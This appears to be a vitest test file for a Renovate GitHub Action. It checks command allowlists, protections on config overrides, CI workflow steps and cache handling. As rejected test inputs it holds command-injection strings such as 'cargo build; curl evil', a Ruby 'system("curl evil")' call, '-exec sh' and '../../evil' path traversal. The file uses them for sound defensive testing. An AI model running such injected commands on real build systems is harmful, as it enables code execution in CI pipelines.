import * as cp from 'child_process'
import * as fs from 'fs'
import * as os from 'os'
import * as path from 'path'
import {load} from 'js-yaml'
import {expect, test} from 'vitest'

const actionPath = path.join(__dirname, '..', '..', 'action.yaml')
const actionYaml = fs.readFileSync(actionPath, 'utf8')
const dockerEntrypointPath = path.join(__dirname, '..', '..', 'docker', 'entrypoint.sh')
const dockerEntrypoint = fs.readFileSync(dockerEntrypointPath, 'utf8')
const readmePath = path.join(__dirname, '..', '..', 'README.md')
const readme = fs.readFileSync(readmePath, 'utf8')
const packageJsonPath = path.join(__dirname, '..', '..', 'package.json')
const packageJson = fs.readFileSync(packageJsonPath, 'utf8')
const workflowsDir = path.join(__dirname, '..', '..', '.github', 'workflows')
const filtersPath = path.join(__dirname, '..', '..', '.github', 'filters.yaml')
const filtersYaml = fs.readFileSync(filtersPath, 'utf8')

function extractBaseConfig(): string {
  const match = /        zzglobal_config: \|-\n([\s\S]*?)^      run: \|/m.exec(actionYaml)

  if (!match?.[1]) {
    throw new Error('Could not extract base global config')
  }

  return match[1].replace(/^          /gm, '')
}

function asRecord(value: unknown): Record<string, unknown> {
  if (!value || typeof value !== 'object' || Array.isArray(value)) {
    throw new Error('Expected JSON object')
  }

  return value as Record<string, unknown>
}

function asSteps(value: unknown): Array<Record<string, unknown>> {
  if (!Array.isArray(value)) {
    throw new Error('Expected workflow steps')
  }

  return value.map(asRecord)
}

function readWorkflow(name = 'main'): Record<string, unknown> {
  return asRecord(load(fs.readFileSync(path.join(workflowsDir, `${name}.yaml`), 'utf8')))
}

function readFilters(): Record<string, unknown> {
  return asRecord(load(filtersYaml))
}

function getJob(name: string, workflow = readWorkflow()): Record<string, unknown> {
  const jobs = asRecord(workflow.jobs)
  return asRecord(jobs[name])
}

function extractAllowedCommands(): RegExp[] {
  const config = JSON.parse(extractBaseConfig()) as Record<string, unknown>
  const patterns = config['allowedCommands']
  if (!Array.isArray(patterns)) {
    throw new Error('allowedCommands is not an array')
  }
  return (patterns as string[]).map(p => new RegExp(p))
}

function isAllowed(patterns: RegExp[], command: string): boolean {
  return patterns.some(re => re.test(command))
}

// Rust ecosystem
test('allowedCommands allows Rust cargo commands', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'cargo update')).toBe(true)
  expect(isAllowed(patterns, 'cargo update -p serde')).toBe(true)
  expect(isAllowed(patterns, 'cargo build')).toBe(true)
  expect(isAllowed(patterns, 'cargo build --locked')).toBe(true)
  expect(isAllowed(patterns, 'cargo test --locked')).toBe(true)
})

test('allowedCommands rejects dangerous Rust cargo commands', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'cargo update -p ../../evil')).toBe(false)
  expect(isAllowed(patterns, 'cargo build; curl evil')).toBe(false)
  expect(isAllowed(patterns, 'cargo test -- --nocapture')).toBe(false)
})

test('allowedCommands rejects Cargo package tokens starting with - or .', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'cargo update -p -evil')).toBe(false)
  expect(isAllowed(patterns, 'cargo update -p .evil')).toBe(false)
  expect(isAllowed(patterns, 'cargo update -p --workspace')).toBe(false)
})

// Go ecosystem
test('allowedCommands allows Go module commands', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'go mod tidy')).toBe(true)
  expect(isAllowed(patterns, 'go mod download')).toBe(true)
  expect(isAllowed(patterns, 'go generate ./...')).toBe(true)
  expect(isAllowed(patterns, 'gofmt -w .')).toBe(true)
  expect(isAllowed(patterns, 'go test ./...')).toBe(true)
})

test('allowedCommands rejects dangerous Go commands', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'go generate ./...; curl evil')).toBe(false)
  expect(isAllowed(patterns, 'gofmt -w ../evil.go')).toBe(false)
  expect(isAllowed(patterns, 'go test ./... -exec sh')).toBe(false)
})

// Ruby ecosystem
test('allowedCommands allows Ruby bundler commands', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'bundle install')).toBe(true)
  expect(isAllowed(patterns, 'bundle install --deployment')).toBe(true)
  expect(isAllowed(patterns, 'bundle lock')).toBe(true)
  expect(isAllowed(patterns, 'bundle update rails')).toBe(true)
  expect(isAllowed(patterns, 'bundle exec rubocop -A .')).toBe(true)
})

test('allowedCommands rejects dangerous Ruby bundler commands', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'bundle update ../../evil')).toBe(false)
  expect(isAllowed(patterns, 'bundle exec rubocop -A .; curl evil')).toBe(false)
  expect(isAllowed(patterns, 'bundle exec ruby -e \'system("curl evil")\'')).toBe(false)
})

test('allowedCommands rejects Bundler package tokens starting with - or .', () => {
  const patterns = extractAllowedCommands()
  expect(isAllowed(patterns, 'bundle update -evil')).toBe(false)
  expect(isAllowed(patterns, 'bundle update .evil')).toBe(false)
  expect(isAllowed(patterns, 'bundle update --all')).toBe(false)
  expect(isAllowed(patterns, 'bundle update --bundler')).toBe(false)
})

test('allowedCommands rejects obsolete .npmrc checkout commands', () => {
  const patterns = extractAllowedCommands()
  const commands = [
    'git checkout -- .npmrc',
    'git checkout -- .npmrc || true',
    '[ -w .npmrc ] && git checkout -- .npmrc',
    '[ -w .npmrc ] && git checkout -- .npmrc || true',
  ]

  for (const command of commands) {
    expect(isAllowed(patterns, command), command).toBe(false)
  }
})

test('allowedCommands permits only the exact Home Assistant add-on release bump command', () => {
  const patterns = extractAllowedCommands()

  expect(isAllowed(patterns, '/bin/bash --noprofile --norc -- .github/scripts/renovate-bump-addon-releases.sh')).toBe(
    true,
  )

  const rejectedCommands = [
    'bash --noprofile --norc -- .github/scripts/renovate-bump-addon-releases.sh',
    '/bin/sh .github/scripts/renovate-bump-addon-releases.sh',
    '/bin/bash .github/scripts/renovate-bump-addon-releases.sh',
    '/bin/bash --noprofile --norc -- .github/scripts/other.sh',
    '/bin/bash --noprofile --norc -- ../renovate-bump-addon-releases.sh',
    '/bin/bash --noprofile --norc -- .github/scripts/renovate-bump-addon-releases.sh --force',
    '/bin/bash --noprofile --norc -- .github/scripts/renovate-bump-addon-releases.sh; curl evil',
  ]

  for (const command of rejectedCommands) {
    expect(isAllowed(patterns, command), command).toBe(false)
  }
})

function extractRenovateVersion(): string {
  const match = /RENOVATE_VERSION:\s*([0-9]+\.[0-9]+\.[0-9]+)/.exec(actionYaml)

  if (!match?.[1]) {
    throw new Error('Could not extract Renovate version')
  }

  return match[1]
}

function compareSemver(left: string, right: string): number {
  const leftParts = left.split('.').map(Number)
  const rightParts = right.split('.').map(Number)

  for (let index = 0; index < Math.max(leftParts.length, rightParts.length); index += 1) {
    const delta = (leftParts[index] ?? 0) - (rightParts[index] ?? 0)

    if (delta !== 0) {
      return delta
    }
  }

  return 0
}

// Simulate expression substitution before Bash runs the Configure step.
function runConfigure(globalConfig: string): {config: Record<string, unknown>; stderr: string} {
  const action = asRecord(load(actionYaml))
  const step = asSteps(asRecord(action.runs).steps).find(candidate => candidate.id === 'configure')
  expect(asRecord(step?.env).global_config).toBe('${{ inputs.global-config }}')
  const script = String(step?.run).replaceAll(/\$\{\{(.*?)\}\}/g, (_, expression: string) =>
    expression.trim() === 'env.global_config' ? globalConfig : 'test',
  )
  const directory = fs.mkdtempSync(path.join(os.tmpdir(), 'configure-'))
  const outputPath = path.join(directory, 'output')

  try {
    const result = cp.spawnSync('bash', ['--noprofile', '--norc', '-Eeuo', 'pipefail', '-c', script], {
      encoding: 'utf8',
      env: {
        PATH: process.env.PATH,
        GITHUB_OUTPUT: outputPath,
        execution_mode: 'container',
        global_config: globalConfig,
        zzglobal_config: extractBaseConfig(),
      },
    })
    expect(result.status, result.stderr).toBe(0)

    const output = /^global-config=(.*)$/m.exec(fs.readFileSync(outputPath, 'utf8'))?.[1] ?? ''
    expect(output, result.stderr).not.toBe('')

    return {config: asRecord(JSON.parse(output)), stderr: result.stderr}
  } finally {
    fs.rmSync(directory, {recursive: true, force: true})
  }
}

test('global-config input reaches the Configure output unaltered and merges with the base config', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))
  const literal = 'a "quoted" \'value\' $HOME ${PATH} $(echo expanded) `echo expanded` C:\\temp\\new\nline'
  const input = JSON.stringify(
    {
      prBodyNotes: [literal],
      onboarding: false,
      description: ['replaced'],
      onboardingConfig: {extends: ['local>owner/preset'], labels: [literal]},
    },
    null,
    2,
  )

  const {config} = runConfigure(`\n${input}\n`)

  expect(config).toEqual({
    ...base,
    prBodyNotes: [literal],
    onboarding: false,
    description: ['replaced'],
    onboardingConfig: {...asRecord(base.onboardingConfig), extends: ['local>owner/preset'], labels: [literal]},
  })
})

test('global-config cannot override protected fields directly, through force, or by legacy name', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))
  const protectedFields = {
    allowedCommands: ['^unsafe$'],
    allowedPostUpgradeCommands: ['^unsafe$'],
    cacheDir: '/tmp/unsafe-cache',
    gitAuthor: 'attacker <attacker@example.com>',
    gitIgnoredAuthors: ['trusted@example.com'],
    platform: 'gitlab',
    repositoryCache: 'enabled',
  }

  const {config} = runConfigure(
    JSON.stringify({
      ...protectedFields,
      timezone: 'UTC',
      force: {...protectedFields, schedule: [], force: {...protectedFields, automerge: false}},
    }),
  )

  expect(config).toEqual({...base, timezone: 'UTC', force: {schedule: [], force: {automerge: false}}})
})

// Renovate lets `force` and `repositories[]` entries supersede the dry-run, repository and branch action inputs
const invocationSettings = {
  autodiscover: true,
  autodiscoverFilter: ['other/*'],
  baseBranch: 'other',
  baseBranches: ['other'],
  baseBranchPatterns: ['other'],
  dryRun: null,
  repositories: ['other/repo'],
  useBaseBranchConfig: 'merge',
}

test('global-config force cannot override invocation settings, while top-level options are kept', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))

  const {config} = runConfigure(
    JSON.stringify({
      ...invocationSettings,
      force: {
        ...invocationSettings,
        schedule: ['at any time'],
        force: {...invocationSettings, automerge: false},
      },
    }),
  )

  expect(config).toEqual({
    ...base,
    ...invocationSettings,
    force: {schedule: ['at any time'], force: {automerge: false}},
  })
})

test('global-config repository entries cannot override protected or invocation settings', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))
  const overrides = {...invocationSettings, allowedCommands: [], allowedPostUpgradeCommands: [], platform: 'gitlab'}

  const {config} = runConfigure(
    JSON.stringify({
      repositories: [
        'owner/plain',
        {...overrides, repository: 'owner/object', labels: ['keep'], force: {...overrides, schedule: []}},
      ],
    }),
  )

  expect(config).toEqual({
    ...base,
    repositories: ['owner/plain', {repository: 'owner/object', labels: ['keep'], force: {schedule: []}}],
  })
})

test('global-config ignores globalExtends with a warning but keeps ordinary presets', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))
  const globalExtends = ['local>owner/admin-preset']
  const presets = {extends: ['local>owner/preset']}
  const repository = {repository: 'owner/object', ...presets, labels: ['keep']}
  const cases = [
    [{...presets, globalExtends}, presets],
    [{force: {globalExtends, force: {globalExtends, ...presets}}}, {force: {force: presets}}],
    [
      {repositories: [{...repository, globalExtends, force: {globalExtends}}]},
      {repositories: [{...repository, force: {}}]},
    ],
  ]

  for (const [input, expected] of cases) {
    const {config, stderr} = runConfigure(JSON.stringify(input))
    expect(config).toEqual({...base, ...expected})
    expect(stderr.match(/globalExtends/g)).toHaveLength(1)
    expect(stderr).not.toContain('admin-preset')
  }

  expect(runConfigure(JSON.stringify(presets)).stderr).not.toContain('globalExtends')
})

test('empty global-config keeps the base config', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))

  for (const input of ['', '{}']) {
    expect(runConfigure(input).config, input).toEqual(base)
  }
})

test('invalid global-config warns and falls back to the base config', () => {
  const base = asRecord(JSON.parse(extractBaseConfig()))
  const inputs = ['{"timezone":', '[]', 'null', ' \n ', '{} {}', '{"onboardingConfig":"x"}', '{"onboardingConfig":[1]}']

  for (const input of inputs) {
    const {config, stderr} = runConfigure(input)

    expect(config, input).toEqual(base)
    expect(stderr, input).toContain('Warning: User global-config is not valid JSON, falling back to base config')
  }
})

test('Renovate runtime env sets the Dependency Dashboard footer with the nested option', () => {
  const action = asRecord(load(actionYaml))
  const envs = asSteps(asRecord(action.runs).steps).map(step => asRecord(step.env ?? {}))
  const env = asRecord(envs.find(candidate => 'RENOVATE_CONFIG' in candidate))

  expect(env).not.toHaveProperty('RENOVATE_DEPENDENCY_DASHBOARD_FOOTER')
  expect(JSON.parse(String(env.RENOVATE_DEPENDENCY_DASHBOARD))).toEqual({
    footer: '\n- [ ] <!-- manual job -->Check here to trigger a Renovate run on this repository\n',
  })
})

test('pinned Renovate version includes the stability-days fix', () => {
  expect(compareSemver(extractRenovateVersion(), '43.234.1')).toBeGreaterThanOrEqual(0)
})

test('README Renovate release link matches the pinned Renovate version', () => {
  expect(readme).toContain(`https://github.com/renovatebot/renovate/releases/tag/${extractRenovateVersion()}`)
})

test('Docker analytics snippets use ESM imports', () => {
  expect(dockerEntrypoint).not.toContain('require(')
  expect(dockerEntrypoint).toMatch(/import fs from ['"]node:fs['"]/)
  expect(dockerEntrypoint).toMatch(/import path from ['"]node:path['"]/)
})

test('Docker analytics snippets never interpolate shell values into JS source', () => {
  const snippets = [...dockerEntrypoint.matchAll(/node --input-type=module -e '([\s\S]*?)'\n/g)].map(
    match => match[1] ?? '',
  )

  expect(snippets).toHaveLength(2)
  for (const snippet of snippets) {
    expect(snippet).not.toMatch(/\$\{/)
    expect(snippet).toContain('process.env.')
  }
})

test('package scripts keep the full workspace build separate from the action build', () => {
  const manifest = asRecord(JSON.parse(packageJson))
  const scripts = asRecord(manifest.scripts)

  expect(manifest.packageManager).toMatch(/^bun@\d+\.\d+\.\d+$/)
  expect(scripts['build-action']).toBe('tsup')
  expect(scripts.build).toBe('bun run build-action && bun run --cwd docs build')
  expect(scripts.test).toBe('vitest run')
})

test('setup keeps Node and filter outputs without bootstrapping dependencies', () => {
  const setup = getJob('setup')
  const outputs = asRecord(setup.outputs)
  const steps = asSteps(setup.steps)

  expect(outputs['dist-changed']).toBe("${{ contains(steps.filter.outputs.changes, 'dist-changed') }}")
  expect(outputs['docs-build-path']).toBe('${{ env.DOCS_BUILD_PATH }}')
  expect(outputs['docs-changed']).toBe("${{ contains(steps.filter.outputs.changes, 'docs-changed') }}")
  expect(outputs['node-version']).toBe('${{ steps.set-node-version.outputs.node-version }}')
  expect(outputs['should-check']).toBe("${{ contains(steps.filter.outputs.changes, 'should-check') }}")
  expect(outputs['action-self-test-changed']).toBe(
    "${{ contains(steps.filter.outputs.changes, 'action-self-test-changed') }}",
  )
  expect(outputs['docs-build-changed']).toBe("${{ contains(steps.filter.outputs.changes, 'docs-build-changed') }}")
  expect(outputs['src-changed']).toBe("${{ contains(steps.filter.outputs.changes, 'src-changed') }}")
  expect(steps.some(step => String(step.run ?? '').includes('bun install'))).toBe(false)
  expect(steps.some(step => String(step.uses ?? '').startsWith('oven-sh/setup-bun@'))).toBe(false)
})

test('CI jobs install with Bun and keep the Node version from setup', () => {
  const jobs = {
    check: 'bun run check',
    test: 'bun run test',
    build: 'bun run build-action',
    'build-docs': 'bun run preview',
    release: 'bun run semantic-release',
  }

  for (const [name, command] of Object.entries(jobs)) {
    const steps = asSteps(getJob(name).steps)
    const uses = steps.map(step => String(step.uses ?? ''))
    const runs = steps.map(step => String(step.run ?? ''))
    const setupNode = steps.find(step => String(step.uses).startsWith('actions/setup-node@'))

    expect(uses, name).toContainEqual(expect.stringMatching(/^oven-sh\/setup-bun@[0-9a-f]{40}$/))
    expect(setupNode?.['with'], name).toMatchObject({'node-version': '${{ needs.setup.outputs.node-version }}'})
    expect(setupNode?.['with'], name).not.toHaveProperty('cache')
    expect(runs, name).toContain('test -f bun.lock && bun install --frozen-lockfile')
    expect(runs, name).toContainEqual(expect.stringContaining(command))
  }
})

test.each(['fro-bot', 'copilot-setup-steps'])('%s agent job installs with Bun like CI', name => {
  const steps = asSteps(getJob(name, readWorkflow(name)).steps)
  const setupNode = steps.find(step => String(step.uses).startsWith('actions/setup-node@'))

  expect(steps.map(step => String(step.uses ?? ''))).toContainEqual(
    expect.stringMatching(/^oven-sh\/setup-bun@[0-9a-f]{40}$/),
  )
  expect(setupNode?.['with']).not.toHaveProperty('cache')
  expect(steps.map(step => step.run)).toContain('test -f bun.lock && bun install --frozen-lockfile')
})

test('dependency review audits Bun dependencies on pull requests and weekly', () => {
  const workflow = readWorkflow('dependency-review')
  const triggers = asRecord(workflow.on)
  const job = getJob('dependency-review', workflow)
  const steps = asSteps(job.steps)
  const review = steps.find(step => String(step.uses).startsWith('actions/dependency-review-action@'))
  const auditIndex = steps.findIndex(step => step.name === 'Audit Bun dependencies')
  const audit = asRecord(steps[auditIndex])
  const setupBunIndex = steps.findIndex(step => String(step.uses).startsWith('oven-sh/setup-bun@'))

  expect(triggers).toHaveProperty('pull_request')
  expect(asSteps(triggers.schedule).map(entry => entry.cron)).toContainEqual(
    expect.stringMatching(/^\d+ \d+ \* \* (?:[0-7]|sun|mon|tue|wed|thu|fri|sat)$/i),
  )
  expect(review?.['if']).toContain("github.event_name == 'pull_request'")
  expect(job['if']).toBeUndefined()
  expect(audit['if']).toBeUndefined()
  expect(setupBunIndex).toBeGreaterThanOrEqual(0)
  expect(setupBunIndex).toBeLessThan(auditIndex)
  expect(audit.shell).toContain('pipefail')
  expect(audit.run).toContain('bun audit --json --audit-level=high')
  expect(audit.run).toContain('GITHUB_STEP_SUMMARY')
})

test('CI filters define the action self-test, source and Docs build inputs', () => {
  const filters = readFilters()

  expect(filters['action-self-test-changed']).toEqual(['action.yaml', 'docker/**'])
  expect(filters['docs-build-changed']).toEqual([
    'docs/**',
    'package.json',
    'bun.lock',
    'bunfig.toml',
    '.github/workflows/main.yaml',
    '.github/filters.yaml',
  ])
  expect(filters['src-changed']).toEqual(expect.arrayContaining(['bun.lock', 'bunfig.toml']))
})

test('self-test runs only for trusted default-branch pushes with action changes', () => {
  const testJob = getJob('test')
  const steps = asSteps(testJob.steps)
  const selfTest = steps.find(step => step.name === 'Self-test')
  if (!selfTest) {
    throw new Error('Could not find self-test step')
  }
  const condition = String(selfTest['if'] ?? '')
  const inputs = asRecord(selfTest['with'])

  const expectedCondition = [
    "github.repository_owner == 'bfra-me'",
    "github.event_name == 'push'",
    'github.ref_name == github.event.repository.default_branch',
    "needs.setup.outputs.action-self-test-changed == 'true'",
  ].join(' && ')

  expect(selfTest.uses).toBe('./')
  expect(condition).toBe(expectedCondition)
  expect(condition).not.toContain('pull_request')
  expect(condition).not.toContain('merge_group')
  expect(inputs['renovate-app-id']).toBe('${{ secrets.APPLICATION_ID }}')
  expect(inputs['renovate-app-private-key']).toBe('${{ secrets.APPLICATION_PRIVATE_KEY }}')
})

function getActionStep(name: string): Record<string, unknown> {
  const steps = asSteps(asRecord(asRecord(load(actionYaml)).runs).steps)
  return asRecord(steps.find(step => step.name === name))
}

function normalizedCondition(step: Record<string, unknown>): string {
  return String(step['if']).replaceAll(/\s+/g, ' ').trim()
}

test('cache is restored whenever enabled, but only full default-branch runs write it', () => {
  const finalize = getActionStep('Finalize Renovate Cache')

  expect(normalizedCondition(getActionStep('Restore Renovate Cache'))).toBe(
    "steps.configure.outputs.enable-cache == 'true'",
  )
  expect(normalizedCondition(finalize)).toBe(
    [
      '(success() || failure())',
      "steps.configure.outputs.enable-cache == 'true'",
      "steps.configure.outputs.dry-run == 'false'",
      "!startsWith(github.event_name, 'pull_request')",
      "(steps.renovate-cache.outputs.cache-hit != 'true' || github.event_name == 'push')",
    ].join(' && '),
  )
  expect(finalize.id).toBe('finalize-cache')
  expect(normalizedCondition(getActionStep('Save Renovate cache'))).toBe(
    "(success() || failure()) && steps.finalize-cache.outputs.save == 'true'",
  )
})

// Shadow every external command the step uses, and empty PATH so nothing real can run.
const finalizeStubs = [
  'PATH=/nonexistent',
  'whoami() { echo runner; }',
  'sudo() { echo "sudo $*"; }',
  'gh() { echo "gh $*"; return "$GH_STATUS"; }',
].join('\n')

function runFinalize(env: Record<string, string>): {log: string[]; outputs: string} {
  const step = getActionStep('Finalize Renovate Cache')
  const script = `${finalizeStubs}\n${String(step.run).replaceAll('/tmp/renovate', '.')}`
  const directory = fs.mkdtempSync(path.join(os.tmpdir(), 'finalize-'))
  const outputPath = path.join(directory, 'output')

  try {
    fs.writeFileSync(outputPath, '')
    const result = cp.spawnSync('bash', ['--noprofile', '--norc', '-Eeuo', 'pipefail', '-c', script], {
      encoding: 'utf8',
      env: {
        PATH: process.env.PATH,
        CACHE_KEY: 'renovate-cache-v1',
        DEFAULT_BRANCH: 'trunk',
        GH_REPO: 'owner/repo',
        GH_STATUS: '0',
        GITHUB_OUTPUT: outputPath,
        GITHUB_REF: 'refs/heads/trunk',
        ...env,
      },
    })
    expect(result.status, result.stderr).toBe(0)

    return {log: result.stdout.split('\n').filter(Boolean), outputs: fs.readFileSync(outputPath, 'utf8')}
  } finally {
    fs.rmSync(directory, {recursive: true, force: true})
  }
}

const chownCall = 'sudo chown -R runner .'
const deleteCall = 'gh cache delete renovate-cache-v1 --ref refs/heads/trunk'

test.each([
  {cacheHit: '', ghStatus: '0', log: [chownCall]},
  {cacheHit: 'false', ghStatus: '0', log: [chownCall]},
  {cacheHit: 'true', ghStatus: '0', log: [chownCall, deleteCall]},
  {cacheHit: 'true', ghStatus: '1', log: [chownCall, deleteCall, 'Could not delete cache for owner/repo']},
])('cache finalize with cache-hit "$cacheHit" and gh status $ghStatus still saves', ({cacheHit, ghStatus, log}) => {
  expect(runFinalize({CACHE_HIT: cacheHit, GH_STATUS: ghStatus})).toEqual({log, outputs: 'save=true\n'})
})

test.each(['refs/heads/main', 'refs/heads/Trunk', 'refs/tags/trunk', 'refs/pull/1/merge'])(
  'cache finalize changes nothing on %s when the default branch is trunk',
  ref => {
    expect(runFinalize({CACHE_HIT: 'true', GITHUB_REF: ref})).toEqual({log: [], outputs: ''})
  },
)

test('cache finalize receives expression values only through env', () => {
  const step = getActionStep('Finalize Renovate Cache')

  expect(step.env).toMatchObject({
    CACHE_HIT: '${{ steps.renovate-cache.outputs.cache-hit }}',
    CACHE_KEY: '${{ steps.configure.outputs.cache-key }}',
    DEFAULT_BRANCH: '${{ github.event.repository.default_branch }}',
  })
  expect(step.run).not.toContain('${{')
})

test('check does not build the root workspace or preview Docs', () => {
  const steps = asSteps(getJob('check').steps)
  const runs = steps.map(step => String(step.run ?? ''))

  expect(runs).not.toContain('bun run build')
  expect(runs.some(run => run.includes('bun run preview'))).toBe(false)
})

test('action build and release use the action-only build command', () => {
  const buildSteps = asSteps(getJob('build').steps)
  const releaseSteps = asSteps(getJob('release').steps)

  expect(buildSteps.map(step => step.run)).toContain('bun run build-action')
  expect(releaseSteps.map(step => step.run)).toContain('bun run build-action')
})

test('build-docs runs the existing preview endpoint check after the Astro build', () => {
  const steps = asSteps(getJob('build-docs').steps)
  const astroBuildIndex = steps.findIndex(step => step.name === 'Build with Astro')
  const previewIndex = steps.findIndex(step => String(step.run ?? '').includes('bun run preview'))
  const preview = steps[previewIndex]

  expect(astroBuildIndex).toBeGreaterThanOrEqual(0)
  expect(previewIndex).toBeGreaterThan(astroBuildIndex)
  expect(String(preview?.run ?? '')).toContain('http://localhost:4321/renovate-action')
  expect(preview?.['working-directory']).toBe('${{ needs.setup.outputs.docs-build-path }}')
})
